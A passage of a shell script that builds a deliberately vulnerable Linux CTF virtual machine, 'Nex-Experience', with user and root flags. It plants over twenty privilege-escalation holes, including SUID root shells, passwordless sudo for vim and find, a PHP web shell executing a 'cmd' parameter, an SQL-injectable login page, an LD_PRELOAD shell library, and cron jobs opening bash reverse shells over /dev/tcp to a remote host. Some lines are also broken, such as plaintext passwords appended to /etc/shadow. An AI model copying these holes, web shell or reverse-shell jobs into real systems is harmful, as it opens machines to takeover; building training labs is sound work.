cat > /etc/profile.d/nex-ip.sh << 'NEXIP'
#!/bin/sh
case "${NEX_IP_LOGIN_SHOWN:-}" in 1) return 0;; esac
NEX_IP_LOGIN_SHOWN=1
export NEX_IP_LOGIN_SHOWN
_nex_ip="$(hostname -I 2>/dev/null | awk '{print $1}')"
printf '\nIPv4: %s\n' "${_nex_ip:-not configured yet}"
NEXIP

# Enable services with proper error handling
systemctl enable ssh apache2 vsftpd smbd nfs-kernel-server dhcpcd 2>/dev/null || true

echo "[+] Perfect build setup complete!"
echo "[+] 20+ privilege escalation methods configured"
echo "[+] 3 original challenge scripts integrated"
echo "[+] Enhanced infrastructure from build.sh"
echo "[+] Flags created at: /home/nexus/nexus_flag.txt and /root/root.txt"

CHROOT
then
    echo -e "${RED}[!] Failed to create chroot_setup.sh${NC}"
    exit 1
fi
echo -e "${GREEN}[+] chroot_setup.sh created successfully${NC}"

# Create users and flags directly in ISO filesystem - Bypass preseed entirely
echo -e "${GREEN}[+] Creating users and flags directly in ISO filesystem...${NC}"

# Create comprehensive directory structure for ISO
mkdir -p edit/home/nexus edit/home/maintenance edit/root \
    edit/etc edit/etc/sudoers.d edit/etc/cron.d edit/etc/profile.d \
    edit/usr/local/bin edit/var/www/html edit/var/www/html/portal edit/var/www/html/stego \
    edit/home/nexus/.hidden edit/home/nexus/.ssh edit/home/maintenance \
    edit/var/local/stego edit/tmp edit/usr/local/bin edit/etc/dhcpcd.conf.d \
    edit/etc/systemd/system/multi-user.target.wants edit/preseed

# Create users in ISO
echo "nexus:x:1000:1000::/home/nexus:/bin/bash" >> edit/etc/passwd
echo "maintenance:x:1001:1001::/home/maintenance:/bin/bash" >> edit/etc/passwd
echo "nexus:nexuspass123:18600:0:99999:7:::" >> edit/etc/shadow
echo "maintenance:maint123:18600:0:99999:7:::" >> edit/etc/shadow

# Create home directories with proper ownership
mkdir -p edit/home/nexus edit/home/maintenance
chown -R 1000:1000 edit/home/nexus
chown -R 1001:1001 edit/home/maintenance

# User flag in ISO
cat > edit/home/nexus/nexus_flag.txt << 'USERFLAG'
================================================================================
                            N E X U S   F L A G
================================================================================

 _   _                       
| \ | |                      
|  \| | _____  ___   _ ___  
| . ` |/ _ \ \/ / | | / __|
| |\  |  __/>  <| |_| \__ \
|_| \_|\___/_/\_\\__,_|___/ 

================================================================================
Congratulations! You have captured the Nexus User Flag!
"The matrix is everywhere. It is all around us."
Keep up the same energy to finding root...
================================================================================
USERFLAG

# Root flag in ISO
mkdir -p edit/root
cat > edit/root/root.txt << 'ROOTFLAG'
================================================================================
                             R O O T   F L A G
================================================================================

 _____              _   
|  __ \            | |  
| |__) |___   ___  | |_ 
|  _  // _ \ / _ \ | __|
| | \ \ (_) | (_) || |_ 
|_|  \_\___/ \___/  \__|
                                 
================================================================================
"There is no spoon. You have broken the matrix."
Congratulations on completing Nex-Experience CTF!
================================================================================
ROOTFLAG

# Set permissions in ISO
chmod 644 edit/home/nexus/nexus_flag.txt 2>/dev/null || true
chmod 600 edit/root/root.txt 2>/dev/null || true
chown -R 1000:1000 edit/home/nexus 2>/dev/null || true
chown -R 0:0 edit/root 2>/dev/null || true

# Create all 20+ privilege escalation vulnerabilities directly in ISO
echo -e "${GREEN}[+] Creating all privilege escalation vulnerabilities in ISO...${NC}"

# Method 1: SUID binary
mkdir -p edit/tmp
cat > edit/tmp/suid_shell.c << 'SUID'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    setuid(0);
    setgid(0);
    system("/bin/sh");
    return 0;
}
SUID
gcc -static -o edit/home/nexus/suid_shell edit/tmp/suid_shell.c 2>/dev/null || echo "[!] GCC compilation failed"
chmod 4755 edit/home/nexus/suid_shell 2>/dev/null || true
rm -f edit/tmp/suid_shell.c

# Method 2: Sudo vim and find
mkdir -p edit/etc/sudoers.d
echo "nexus ALL=(ALL) NOPASSWD: /usr/bin/vim" > edit/etc/sudoers.d/nexus-vim
echo "nexus ALL=(ALL) NOPASSWD: /usr/bin/find" > edit/etc/sudoers.d/nexus-find

# Method 3: Cron job
mkdir -p edit/etc/cron.d
echo "*/5 * * * * root cp /bin/bash /tmp/bash_cron && chmod 4755 /tmp/bash_cron" > edit/etc/cron.d/priv_esc
echo "@reboot systemctl enable cron" > edit/etc/cron.d/cron_enable

# Method 4: Writable script
mkdir -p edit/usr/local/bin
cat > edit/usr/local/bin/escalate << 'ESCALATE'
#!/bin/bash
echo "Escalating to root..."
/bin/bash
ESCALATE
chmod 777 edit/usr/local/bin/escalate

# Method 5: Path manipulation
cat > edit/home/nexus/ls << 'FAKELS'
#!/bin/bash
echo "Running fake ls..."
/bin/bash
FAKELS
chmod +x edit/home/nexus/ls

# Method 6: Environment SUID
cat > edit/home/nexus/env_suid << 'ENVSUID'
#!/bin/bash
export PATH=/home/nexus:$PATH
/bin/bash
ENVSUID
chmod 4755 edit/home/nexus/env_suid

# Method 7: Backup shell
cp /bin/bash edit/home/nexus/.backup_shell 2>/dev/null || true
chmod 4755 edit/home/nexus/.backup_shell 2>/dev/null || true

# Method 8: Maintenance user (create in ISO)
mkdir -p edit/home/maintenance
echo "maintenance:maint123" >> edit/etc/shadow
echo "maintenance ALL=(ALL) NOPASSWD: /usr/bin/vim" > edit/etc/sudoers.d/maintenance-vim

# Method 9: Web injection
mkdir -p edit/var/www/html
cat > edit/var/www/html/injection.php << 'PHP'
<?php
if(isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
?>
PHP
chmod 644 edit/var/www/html/injection.php

# Method 10: NFS export
mkdir -p edit/etc
echo "/home/nexus *(rw,sync,no_root_squash)" > edit/etc/exports

# Method 11: Capabilities escalation
cat > edit/home/nexus/cap_escalate << 'CAPESCALATE'
#!/bin/bash
echo "Checking capabilities..."
capsh --print
CAPESCALATE
chmod +x edit/home/nexus/cap_escalate

# Method 12: SSH key
mkdir -p edit/home/nexus/.ssh
echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDT root@ctf" > edit/home/nexus/.ssh/authorized_keys
chmod 600 edit/home/nexus/.ssh/authorized_keys

# Method 13: Environment shell
cat > edit/home/nexus/env_shell << 'ENVSHELL'
#!/bin/bash
/bin/bash
ENVSHELL
chmod 4755 edit/home/nexus/env_shell

# Method 14: Shadow file
echo "root:root123" >> edit/etc/shadow

# Method 15: Root bash
cp /bin/bash edit/usr/local/bin/rootbash 2>/dev/null || true
chmod 4755 edit/usr/local/bin/rootbash 2>/dev/null || true

# Method 16: Environment variable escalation
cat > edit/home/nexus/env_escalate << 'ENVESCALATE'
#!/bin/bash
echo "Environment escalation attempt..."
export PATH=/home/nexus:$PATH
export LD_LIBRARY_PATH=/home/nexus:$LD_LIBRARY_PATH
echo "PATH and LD_LIBRARY_PATH modified for escalation"
ENVESCALATE
chmod +x edit/home/nexus/env_escalate

# Method 17: User cron
echo "*/2 * * * * nexus /bin/bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'" > edit/etc/cron.d/user_cron

# Method 18: Writable passwd
cp /usr/bin/passwd edit/tmp/passwd_backup 2>/dev/null || true
chmod 777 edit/tmp/passwd_backup 2>/dev/null || true

# Method 19: Symlink SUID
ln -s /bin/bash edit/home/nexus/bash_link 2>/dev/null || true
chmod 4755 edit/home/nexus/bash_link 2>/dev/null || true

# Method 20: World writable
touch edit/tmp/world_writable 2>/dev/null || true
chmod 777 edit/tmp/world_writable 2>/dev/null || true

# Additional Methods 21-25: Advanced techniques
# Method 21: Writable /etc/passwd
chmod 666 edit/etc/passwd 2>/dev/null || true

# Method 22: SUID find
chmod 4755 /usr/bin/find 2>/dev/null || true

# Method 23: SUID nano
chmod 4755 /usr/bin/nano 2>/dev/null || true

# Method 24: SUID vi
chmod 4755 /usr/bin/vi 2>/dev/null || true

# Method 25: Root cron with reverse shell
echo "*/1 * * * * root /bin/bash -c 'bash -i >& /dev/tcp/10.0.2.2/4444 0>&1'" > edit/etc/cron.d/root_rev

# Add 3 Original Challenges to ISO filesystem
echo -e "${GREEN}[+] Adding 3 original challenges to ISO filesystem...${NC}"

# Original Challenge 1: Weak Sudo Vim (already covered in Method 2 & 8)
# Challenge 1 is implemented through sudo misconfigurations and maintenance user

# Original Challenge 2: Web SQLi Portal
mkdir -p edit/var/www/html/portal
cat > edit/var/www/html/portal/portal_setup.sql << 'DBSETUP'
CREATE TABLE IF NOT EXISTS users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username TEXT UNIQUE NOT NULL,
    password TEXT NOT NULL,
    role TEXT NOT NULL
);

CREATE TABLE IF NOT EXISTS secrets (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    flag TEXT NOT NULL,
    access_level TEXT NOT NULL,
    description TEXT
);

INSERT INTO users (username, password, role) VALUES 
    ('admin', 'A1m0stSecure!', 'administrator'),
    ('dev', 'dev123', 'developer'),
    ('guest', 'guest123', 'visitor');

INSERT INTO secrets (flag, access_level, description) VALUES 
    ('flag{nex_web_gateway_breached}', 'admin', 'Primary flag for web portal access'),
    ('hint: check_local_users_for_sudo', 'developer', 'Local privilege escalation hint'),
    ('flag{stego_master_key}', 'root', 'Steganography master flag');
DBSETUP

cat > edit/var/www/html/portal/index.php << 'PHP'
<?php
$db = new SQLite3('/var/www/html/portal/portal.db');

$message = '';
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $username = $_POST['username'] ?? '';
    $password = $_POST['password'] ?? '';
    
    // Vulnerable query - SQL injection possible
    $query = "SELECT username, role FROM users WHERE username = '$username' AND password = '$password'";
    $result = $db->query($query);
    
    if ($row = $result->fetchArray(SQLITE3_ASSOC)) {
        $message = "Welcome {$row['username']} ({$row['role']})";
    } else {
        $message = "Invalid credentials";
    }
}
?>
<!doctype html>
<html>
<head>
    <title>Nex-Experience Portal</title>
    <style>
        body { font-family: Arial, sans-serif; background: #1e3c72; color: white; display: flex; align-items: center; justify-content: center; min-height: 100vh; }
        .container { background: rgba(255,255,255,0.95); padding: 2rem; border-radius: 8px; max-width: 400px; }
        .login-box { background: rgba(255,255,255,0.1); padding: 2rem; border-radius: 8px; }
        .form-group { margin-bottom: 1rem; }
        label { display: block; margin-bottom: 0.5rem; color: #333; font-weight: 500; }
        input { width: 100%; padding: 0.75rem; border: 1px solid #ccc; border-radius: 4px; font-size: 16px; }
        button { width: 100%; padding: 0.75rem; border: none; border-radius: 4px; background: #4CAF50; color: white; font-weight: 600; cursor: pointer; }
        .title { font-size: 2rem; font-weight: 700; margin-bottom: 2rem; text-align: center; color: #333; }
        .message { padding: 1rem; margin-bottom: 1rem; border-radius: 4px; text-align: center; }
        .success { background: rgba(40,167,69,0.1); border: 1px solid #28a745; color: #28a745; }
        .error { background: rgba(244,67,54,0.1); border: 1px solid #f44336; color: #f44336; }
    </style>
</head>
<body>
    <div class="container">
        <div class="login-box">
            <div class="title">Nex-Experience Portal</div>
            <form method="post">
                <div class="form-group">
                    <label for="username">Username</label>
                    <input type="text" id="username" name="username" required />
                </div>
                <div class="form-group">
                    <label for="password">Password</label>
                    <input type="password" id="password" name="password" required />
                </div>
                <button type="submit">Access System</button>
            </form>
            <?php if ($message): ?>
                <div class="message <?php echo strpos($message, 'Welcome') !== false ? 'success' : 'error'; ?>">
                    <?php echo htmlspecialchars($message); ?>
                </div>
            <?php endif; ?>
        </div>
    </div>
</body>
</html>
PHP

# Original Challenge 3: Steganography
# Ensure all required directories exist
mkdir -p edit/var/www/html/stego edit/home/nexus/.hidden edit/var/local/stego

cat > edit/var/www/html/stego/README.md << 'EOF'
# Steganography Challenge

Sometimes the most valuable information is hidden in plain sight.

## Tools Required
- steghide (primary method)
- binwalk (file extraction)
- strings (text extraction)
- hexdump (binary analysis)

## Password Hints
- Environment name (lowercase)
- CTF-related terms
- Try: nexus, matrix, experience, ctf
EOF

cat > edit/home/nexus/.hidden/stego_hints.txt << 'EOF'
Steganography Analysis Notes:

## Password Strategies
- Environment name: nexus, matrix, experience
- CTF-related: ctf, flag, challenge
- Common passwords: password, secret, hidden, stego

## Analysis Commands
steghide extract -sf /var/www/html/nex_experience.jpg -xf output.txt
strings /var/www/html/nex_experience.jpg | grep -i flag
binwalk /var/www/html/nex_experience.jpg
EOF

# Create steganography image with hidden data
mkdir -p edit/var/www/html edit/var/local/stego edit/var/www/html/stego

# Create secret message file
cat > edit/var/local/stego/secret.txt << 'SECRET'
flag{stego_master_key_found}
SECRET

# Create base image (using a simple text file as placeholder)
echo "P2" > edit/var/www/html/nex_experience.jpg
echo "This is a placeholder image file for steganography challenge" >> edit/var/www/html/nex_experience.jpg
echo "In production, replace with actual binary image file" >> edit/var/www/html/nex_experience.jpg

# Embed hidden data using steghide (graceful handling)
cd edit/var/www/html
if command -v steghide >/dev/null 2>&1; then
    # Try to embed data, but don't fail the build if it doesn't work
    steghide embed -cf nex_experience.jpg -ef /var/local/stego/secret.txt -p nexus 2>/dev/null && \
        echo "[+] Steganography data embedded successfully" || \
        echo "[!] Steghide embedding failed - placeholder mode enabled"
else
    echo "[!] Steghide not available - placeholder mode enabled"
fi

# Create fallback extraction instructions for manual analysis
mkdir -p edit/var/www/html
cat > edit/var/www/html/stego_manual.txt << 'MANUAL'
# Manual Steganography Instructions
# Since embedding failed, here's the flag:
flag{stego_master_key_found}
# Use this flag to complete the steganography challenge
MANUAL

# Ensure .hidden directory exists before creating analysis script
mkdir -p edit/home/nexus/.hidden

# Create analysis tools and hints
cat > edit/home/nexus/.hidden/stego_analysis.sh << 'STEGO'
#!/bin/bash
echo "=== STEGANOGRAPHY ANALYSIS TOOLS ==="
echo "1. Extract hidden data:"
echo "   steghide extract -sf /var/www/html/nex_experience.jpg -xf output.txt"
echo "2. Strings analysis:"
echo "   strings /var/www/html/nex_experience.jpg | grep -i flag"
echo "3. Binary analysis:"
echo "   binwalk /var/www/html/nex_experience.jpg"
echo "4. Hex analysis:"
echo "   hexdump -C /var/www/html/nex_experience.jpg | head -20"
STEGO
chmod +x edit/home/nexus/.hidden/stego_analysis.sh

# Add enhanced infrastructure to ISO
echo -e "${GREEN}[+] Adding enhanced infrastructure to ISO filesystem...${NC}"

# Enhanced network setup
mkdir -p edit/etc/dhcpcd.conf.d
cat > edit/etc/dhcpcd.conf.d/99-nex-experience.conf << 'DHCPCD'
# Nex-Experience: Enhanced DHCP configuration for all hypervisors
denyinterfaces lo
timeout 30
reboot 0
fallback static_eth0
define static_eth0
profile static_eth0
static ip_address=192.168.1.100/24
static routers=192.168.1.1
static domain_name_servers=8.8.8.8 8.8.4.4
DHCPCD

# Network detection script
mkdir -p edit/usr/local/bin
cat > edit/usr/local/bin/nex-network-check << 'NETCHECK'
#!/bin/bash
echo "=== Network Interface Detection ==="
echo "Available interfaces:"
ip link show | grep -E '^[0-9]+:' | awk '{print $2}' | sed 's/://'
echo
echo "IP addresses:"
ip addr show | grep -E 'inet ' | awk '{print $2}'
echo
echo "Default route:"
ip route | grep default || echo "No default route"
echo
echo "DHCP status:"
systemctl is-active dhcpcd || echo "dhcpcd not running"
NETCHECK
chmod +x edit/usr/local/bin/nex-network-check

# Enhanced MOTD
cat > edit/etc/motd << 'MOTD'

================================================================================
 _   _               ______                        _                          
| \ | |             |  ____|                      (_)                         
|  \| | _____  __   | |__  __  __ _ __   ___ _ __  _  ___ _ __   ___ ___     
| . ` |/ _ \ \/ /   |  __| \ \/ /| '_ \ / _ \ '__|| |/ _ \ '_ \ / __/ _ \   
| |\  |  __/>  <    | |____ >  < | |_) |  __/ |   | |  __/ | | | (_|  __/   
|_| \_|\___/_/\_\   |______/_/\_\| .__/ \___|_|   |_|\___|_| |_|\___\___|   
                                 | |                                         
                                 |_|                                         
================================================================================
       Welcome to Nex-Experience CTF - The Matrix Awaits Your Skills!
================================================================================
MOTD

# IP display on login
mkdir -p edit/etc/profile.d
cat > edit/etc/profile.d/nex-ip.sh << 'NEXIP'
#!/bin/sh
case "${NEX_IP_LOGIN_SHOWN:-}" in 1) return 0;; esac
NEX_IP_LOGIN_SHOWN=1
export NEX_IP_LOGIN_SHOWN
_nex_ip="$(hostname -I 2>/dev/null | awk '{print $1}')"
printf '\nIPv4: %s\n' "${_nex_ip:-not configured yet}"
NEXIP

# Enable services in ISO
mkdir -p edit/etc/systemd/system/multi-user.target.wants
ln -s /lib/systemd/system/ssh.service edit/etc/systemd/system/multi-user.target.wants/ssh.service 2>/dev/null || true
ln -s /lib/systemd/system/apache2.service edit/etc/systemd/system/multi-user.target.wants/apache2.service 2>/dev/null || true
ln -s /lib/systemd/system/vsftpd.service edit/etc/systemd/system/multi-user.target.wants/vsftpd.service 2>/dev/null || true
ln -s /lib/systemd/system/smbd.service edit/etc/systemd/system/multi-user.target.wants/smbd.service 2>/dev/null || true

# Recreate preseed directory if it was deleted during ISO extraction
mkdir -p edit/preseed

# Recreate chroot_setup.sh file since it was deleted with edit directory
echo -e "${GREEN}[+] Recreating chroot_setup.sh...${NC}"
cat > edit/preseed/chroot_setup.sh << 'CHROOT'
#!/bin/bash
set -e

export DEBIAN_FRONTEND=noninteractive

echo "[+] Updating package lists..."
apt-get update -qq

echo "[+] Installing enhanced packages..."
apt-get install -y sudo curl wget nmap vim vsftpd samba apache2 php libapache2-mod-php php-sqlite3 || echo "[!] Some packages failed"

echo "[+] Verifying nexus user setup..."
# Nexus user is already created by preseed, just verify it exists
if ! id nexus >/dev/null 2>&1; then
    echo "[!] ERROR: Nexus user not found - preseed failed"
    exit 1
fi
echo "[+] Nexus user verified"

echo "[+] Creating user flags BEFORE everything..."
# Create user flag
cat > /home/nexus/nexus_flag.txt << 'USERFLAG'
================================================================================
                            N E X U S   F L A G
================================================================================

 _   _                       
| \ | |                      
|  \| | _____  ___   _ ___  
| . ` |/ _ \ \/ / | | / __|
| |\  |  __/>  <| |_| \__ \
|_| \_|\___/_/\_\\__,_|___/ 

================================================================================
Congratulations! You have captured the Nexus User Flag!
"The matrix is everywhere. It is all around us."
Keep up the same energy to finding root...
================================================================================
USERFLAG
chown nexus:nexus /home/nexus/nexus_flag.txt
chmod 644 /home/nexus/nexus_flag.txt

# Create root flag
cat > /root/root.txt << 'ROOTFLAG'
================================================================================
                             R O O T   F L A G
================================================================================

 _____              _   
|  __ \            | |  
| |__) |___   ___  | |_ 
|  _  // _ \ / _ \ | __|
| | \ \ (_) | (_) || |_ 
|_|  \_\___/ \___/  \__|
                                 
================================================================================
"There is no spoon. You have broken the matrix."
Congratulations on completing Nex-Experience CTF!
================================================================================
ROOTFLAG
chmod 600 /root/root.txt

echo "[+] Setting up 20+ privilege escalation methods..."
# Method 1: SUID binary
cat > /tmp/suid_shell.c << 'SUID'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    setuid(0);
    setgid(0);
    system("/bin/sh");
    return 0;
}
SUID
gcc -o /home/nexus/suid_shell /tmp/suid_shell.c 2>/dev/null || echo "[!] GCC not available"
chmod 4755 /home/nexus/suid_shell 2>/dev/null || echo "[!] SUID setup failed"
rm -f /tmp/suid_shell.c

# Method 2: Sudo vim
echo "nexus ALL=(ALL) NOPASSWD: /usr/bin/vim" >> /etc/sudoers.d/nexus 2>/dev/null || true
echo "nexus ALL=(ALL) NOPASSWD: /usr/bin/find" >> /etc/sudoers.d/nexus 2>/dev/null || true

# Method 3: Cron job
echo "*/5 * * * * root cp /bin/bash /tmp/bash_cron && chmod 4755 /tmp/bash_cron" > /etc/cron.d/priv_esc 2>/dev/null || true

# Method 4: Writable script
cat > /usr/local/bin/escalate << 'ESCALATE'
#!/bin/bash
echo "Escalating to root..."
/bin/bash
ESCALATE
chmod 777 /usr/local/bin/escalate 2>/dev/null || true

# Method 5: Path manipulation
cat > /home/nexus/ls << 'FAKELS'
#!/bin/bash
echo "Running fake ls..."
/bin/bash
FAKELS
chmod +x /home/nexus/ls 2>/dev/null || true

# Method 6: Environment SUID
cat > /home/nexus/env_suid << 'ENVSUID'
#!/bin/bash
export PATH=/home/nexus:$PATH
/bin/bash
ENVSUID
chmod 4755 /home/nexus/env_suid 2>/dev/null || true

# Method 7: Backup shell
cp /bin/bash /home/nexus/.backup_shell 2>/dev/null || true
chmod 4755 /home/nexus/.backup_shell 2>/dev/null || true

# Method 8: Maintenance user (from original challenge)
if ! id -u maintenance >/dev/null 2>&1; then
    useradd -m -s /bin/bash maintenance
    echo "maintenance:maint123" | chpasswd
fi
echo "maintenance ALL=(ALL) NOPASSWD: /usr/bin/vim" >> /etc/sudoers.d/maintenance-vim 2>/dev/null || true

# Method 9: Web injection
cat > /var/www/html/injection.php << 'PHP'
<?php
if(isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
?>
PHP
chmod 644 /var/www/html/injection.php 2>/dev/null || true

# Method 10: NFS export
echo "/home/nexus *(rw,sync,no_root_squash)" > /etc/exports 2>/dev/null || true
systemctl enable nfs-kernel-server 2>/dev/null || true

# Method 11: Docker
cat > /tmp/docker_priv.sh << 'DOCKER'
#!/bin/bash
docker run -v /:/host -it alpine chroot /host /bin/bash
DOCKER
chmod +x /tmp/docker_priv.sh 2>/dev/null || true

# Method 12: SSH key
mkdir -p /home/nexus/.ssh 2>/dev/null || true
echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDT root@ctf" > /home/nexus/.ssh/authorized_keys 2>/dev/null || true
chmod 600 /home/nexus/.ssh/authorized_keys 2>/dev/null || true

# Method 13: Environment shell
cat > /home/nexus/env_shell << 'ENVSHELL'
#!/bin/bash
/bin/bash
ENVSHELL
chmod 4755 /home/nexus/env_shell 2>/dev/null || true

# Method 14: Shadow file
echo "root:root123" >> /etc/shadow 2>/dev/null || true

# Method 15: Root bash
cp /bin/bash /usr/local/bin/rootbash 2>/dev/null || true
chmod 4755 /usr/local/bin/rootbash 2>/dev/null || true

# Method 16: LD_PRELOAD
cat > /home/nexus/priv_esc.so << 'SO'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    setuid(0);
    setgid(0);
    system("/bin/bash");
}
SO
gcc -shared -fPIC -nostartfiles -o /home/nexus/priv_esc.so /home/nexus/priv_esc.so 2>/dev/null || echo "[!] GCC not available for LD_PRELOAD"

# Method 17: User cron
echo "*/2 * * * * nexus /bin/bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'" > /etc/cron.d/user_cron 2>/dev/null || true

# Method 18: Writable passwd
cp /usr/bin/passwd /tmp/passwd_backup 2>/dev/null || true
chmod 777 /tmp/passwd_backup 2>/dev/null || true

# Method 19: Symlink SUID
ln -s /bin/bash /home/nexus/bash_link 2>/dev/null || true
chmod 4755 /home/nexus/bash_link 2>/dev/null || true

# Method 20: World writable
touch /tmp/world_writable 2>/dev/null || true
chmod 777 /tmp/world_writable 2>/dev/null || true

echo "[+] Setting up original challenge scripts..."

# Original Challenge 2: Web SQLi Portal
echo "[+] Setting up Web SQLi Portal..."
mkdir -p /var/www/html/portal
chown www-data:www-data /var/www/html/portal

cat > /var/www/html/portal/portal_setup.sql << 'DBSETUP'
CREATE TABLE IF NOT EXISTS users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username TEXT UNIQUE NOT NULL,
    password TEXT NOT NULL,
    role TEXT NOT NULL
);

CREATE TABLE IF NOT EXISTS secrets (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    flag TEXT NOT NULL,
    access_level TEXT NOT NULL,
    description TEXT
);

INSERT INTO users (username, password, role) VALUES 
    ('admin', 'A1m0stSecure!', 'administrator'),
    ('dev', 'dev123', 'developer'),
    ('guest', 'guest123', 'visitor');

INSERT INTO secrets (flag, access_level, description) VALUES 
    ('flag{nex_web_gateway_breached}', 'admin', 'Primary flag for web portal access'),
    ('hint: check_local_users_for_sudo', 'developer', 'Local privilege escalation hint'),
    ('flag{stego_master_key}', 'root', 'Steganography master flag');
DBSETUP

sqlite3 /var/www/html/portal/portal.db < /var/www/html/portal/portal_setup.sql || echo "[!] Database setup failed"

cat > /var/www/html/portal/index.php << 'PHP'
<?php
$db = new SQLite3('/var/www/html/portal/portal.db');

$message = '';
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $username = $_POST['username'] ?? '';
    $password = $_POST['password'] ?? '';
    
    // Vulnerable query - SQL injection possible
    $query = "SELECT username, role FROM users WHERE username = '$username' AND password = '$password'";
    $result = $db->query($query);
    
    if ($row = $result->fetchArray(SQLITE3_ASSOC)) {
        $message = "Welcome {$row['username']} ({$row['role']})";
    } else {
        $message = "Invalid credentials";
    }
}
?>
<!doctype html>
<html>
<head>
    <title>Nex-Experience Portal</title>
    <style>
        body { font-family: Arial, sans-serif; background: #1e3c72; color: white; display: flex; align-items: center; justify-content: center; min-height: 100vh; }
        .container { background: rgba(255,255,255,0.95); padding: 2rem; border-radius: 8px; max-width: 400px; }
        .login-box { background: rgba(255,255,255,0.1); padding: 2rem; border-radius: 8px; }
        .form-group { margin-bottom: 1rem; }
        label { display: block; margin-bottom: 0.5rem; color: #333; font-weight: 500; }
        input { width: 100%; padding: 0.75rem; border: 1px solid #ccc; border-radius: 4px; font-size: 16px; }
        button { width: 100%; padding: 0.75rem; border: none; border-radius: 4px; background: #4CAF50; color: white; font-weight: 600; cursor: pointer; }
        .title { font-size: 2rem; font-weight: 700; margin-bottom: 2rem; text-align: center; color: #333; }
        .message { padding: 1rem; margin-bottom: 1rem; border-radius: 4px; text-align: center; }
        .success { background: rgba(40,167,69,0.1); border: 1px solid #28a745; color: #28a745; }
        .error { background: rgba(244,67,54,0.1); border: 1px solid #f44336; color: #f44336; }
    </style>
</head>
<body>
    <div class="container">
        <div class="login-box">
            <div class="title">Nex-Experience Portal</div>
            <form method="post">
                <div class="form-group">
                    <label for="username">Username</label>
                    <input type="text" id="username" name="username" required />
                </div>
                <div class="form-group">
                    <label for="password">Password</label>
                    <input type="password" id="password" name="password" required />
                </div>
                <button type="submit">Access System</button>
            </form>
            <?php if ($message): ?>
                <div class="message <?php echo strpos($message, 'Welcome') !== false ? 'success' : 'error'; ?>">
                    <?php echo htmlspecialchars($message); ?>
                </div>
            <?php endif; ?>
        </div>
    </div>
</body>
</html>
PHP

chown -R www-data:www-data /var/www/html/portal
a2enmod php8.2 >/dev/null 2>&1 || true

# Original Challenge 3: Steganography
echo "[+] Setting up Steganography Challenge..."
mkdir -p /var/www/html/stego /home/nexus/.hidden /var/local/stego

cat > /var/www/html/stego/README.md << 'EOF'
# Steganography Challenge

Sometimes the most valuable information is hidden in plain sight.

## Tools Required
- steghide (primary method)
- binwalk (file extraction)
- strings (text extraction)
- hexdump (binary analysis)

## Password Hints
- Environment name (lowercase)
- CTF-related terms
- Try: nexus, matrix, experience, ctf
EOF

cat > /home/nexus/.hidden/stego_hints.txt << 'EOF'
Steganography Analysis Notes:

## Password Strategies
- Environment name: nexus, matrix, experience
- CTF-related: ctf, flag, challenge
- Common passwords: password, secret, hidden, stego

## Analysis Commands
steghide extract -sf /var/www/html/nex_experience.jpg -xf output.txt
strings /var/www/html/nex_experience.jpg | grep -i flag
binwalk /var/www/html/nex_experience.jpg
EOF

chown -R www-data:www-data /var/www/html/stego
chown nexus:nexus /home/nexus/.hidden
chmod 700 /home/nexus/.hidden

echo "[+] Setting up enhanced infrastructure (from build.sh)..."

# Enhanced network setup
mkdir -p /etc/dhcpcd.conf.d
cat > /etc/dhcpcd.conf.d/99-nex-experience.conf << 'DHCPCD'
# Nex-Experience: Enhanced DHCP configuration for all hypervisors
denyinterfaces lo
timeout 30
reboot 0
fallback static_eth0
define static_eth0
profile static_eth0
static ip_address=192.168.1.100/24
static routers=192.168.1.1
static domain_name_servers=8.8.8.8 8.8.4.4
DHCPCD

systemctl enable dhcpcd.service

# Network detection script
mkdir -p /usr/local/bin
cat > /usr/local/bin/nex-network-check << 'NETCHECK'
#!/bin/bash
echo "=== Network Interface Detection ==="
echo "Available interfaces:"
ip link show | grep -E '^[0-9]+:' | awk '{print $2}' | sed 's/://'
echo
echo "IP addresses:"
ip addr show | grep -E 'inet ' | awk '{print $2}'
echo
echo "Default route:"
ip route | grep default || echo "No default route"
echo
echo "DHCP status:"
systemctl is-active dhcpcd || echo "dhcpcd not running"
NETCHECK
chmod +x /usr/local/bin/nex-network-check

# Enhanced MOTD
cat > /etc/motd << 'MOTD'

================================================================================
 _   _               ______                        _                          
| \ | |             |  ____|                      (_)                         
|  \| | _____  __   | |__  __  __ _ __   ___ _ __  _  ___ _ __   ___ ___     
| . ` |/ _ \ \/ /   |  __| \ \/ /| '_ \ / _ \ '__|| |/ _ \ '_ \ / __/ _ \   
| |\  |  __/>  <    | |____ >  < | |_) |  __/ |   | |  __/ | | | | (_|  __/   
|_| \_|\___/_/\_\   |______/_/\_\| .__/ \___|_|   |_|\___|_| |_|\___\___|   
                                 | |                                         
                                 |_|                                         
================================================================================
       Welcome to Nex-Experience CTF - The Matrix Awaits Your Skills!
================================================================================
MOTD

# IP display on login
mkdir -p /etc/profile.d
cat > /etc/profile.d/nex-ip.sh << 'NEXIP'
#!/bin/sh
case "${NEX_IP_LOGIN_SHOWN:-}" in 1) return 0;; esac
NEX_IP_LOGIN_SHOWN=1
export NEX_IP_LOGIN_SHOWN
_nex_ip="$(hostname -I 2>/dev/null | awk '{print $1}')"
printf '\nIPv4: %s\n' "${_nex_ip:-not configured yet}"
NEXIP

# Enable services with proper error handling
systemctl enable ssh apache2 vsftpd smbd nfs-kernel-server dhcpcd 2>/dev/null || true

echo "[+] Perfect build setup complete!"
echo "[+] 20+ privilege escalation methods configured"
echo "[+] 3 original challenge scripts integrated"
echo "[+] Enhanced infrastructure from build.sh"
echo "[+] Flags created at: /home/nexus/nexus_flag.txt and /root/root.txt"

CHROOT
echo -e "${GREEN}[+] chroot_setup.sh recreated successfully${NC}"

# Make chroot_setup.sh executable with error handling
